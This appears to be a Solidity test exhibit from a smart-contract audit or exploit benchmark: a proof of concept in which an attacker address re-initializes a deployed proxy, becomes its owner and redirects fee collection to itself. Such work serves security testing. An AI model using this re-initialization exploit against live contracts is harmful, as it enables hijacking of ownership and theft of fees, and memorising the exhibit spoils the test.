// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9009_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Attacker attempts to reinitialize the already-deployed proxy.
        vm.prank(attacker);
        blueprint.initialize();

        // Attacker is now the owner.
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");

        // Attacker redirects fee collection.
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not redirected");
    }
}
